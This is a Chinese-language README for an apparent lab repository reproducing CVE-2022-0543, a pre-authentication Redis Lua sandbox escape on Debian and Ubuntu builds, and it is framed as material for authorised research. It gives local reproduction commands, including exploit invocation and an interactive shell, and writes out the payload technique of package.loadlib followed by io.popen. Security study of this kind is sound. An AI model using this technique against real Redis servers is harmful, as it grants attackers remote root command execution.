# CVE-2022-0543 — Redis Lua 沙箱逃逸 RCE 复现

> 仅供授权安全研究与防御学习。

## 漏洞概述

| 项 | 值 |
|---|---|
| CVE | CVE-2022-0543 |
| CVSS | **10.0 Critical** |
| 类型 | Lua 沙箱逃逸 → 远程代码执行 (RCE) |
| 影响 | Debian 9/10/11, Ubuntu 20.04/21.10 上的所有 Redis 版本 |
| 利用条件 | **预认证**，无密码 + 网络可达即可 |
| 根因 | Debian 打包 Redis 时使用系统 liblua5.1.so（动态链接），Lua 解释器初始化时加载了 `package` 库但忘记清除 `package` 全局变量，导致 `package.loadlib` 可用于加载任意共享库 |

## 快速复现

```bash
# 1. 启动环境
bash scripts/start.sh

# 2. 验证漏洞存在
bash scripts/verify.sh

# 3. 执行利用
python3 src/exploit.py --rhost 127.0.0.1 --rport 6379 --cmd id
# 期望: uid=0(root)

# 4. 交互式 shell
python3 src/exploit.py --rhost 127.0.0.1 --rport 6379

# 5. 清理
bash scripts/stop.sh
```

## 利用原理

```
攻击者                    目标 Redis (Debian 打包)
  |                            |
  |--- EVAL <lua payload> --->|
  |                            | Lua 沙箱内:
  |                            |   package.loadlib("liblua5.1.so", "luaopen_io")
  |                            |   → 获得 io 库
  |                            |   io.popen("id"):read("*a")
  |                            |   → 执行系统命令
  |<-- 命令输出 --------------|
```

## 漏洞分支

| 分支 | CVE | 状态 |
|------|-----|------|
| `main` | — | 项目总览 |
| `cve-2022-0543` | CVE-2022-0543 (Lua 沙箱逃逸) | ✅ 已复现 |

## 仓库地址

https://github.com/ly-test-fuzz/redis-replication-rce-lab
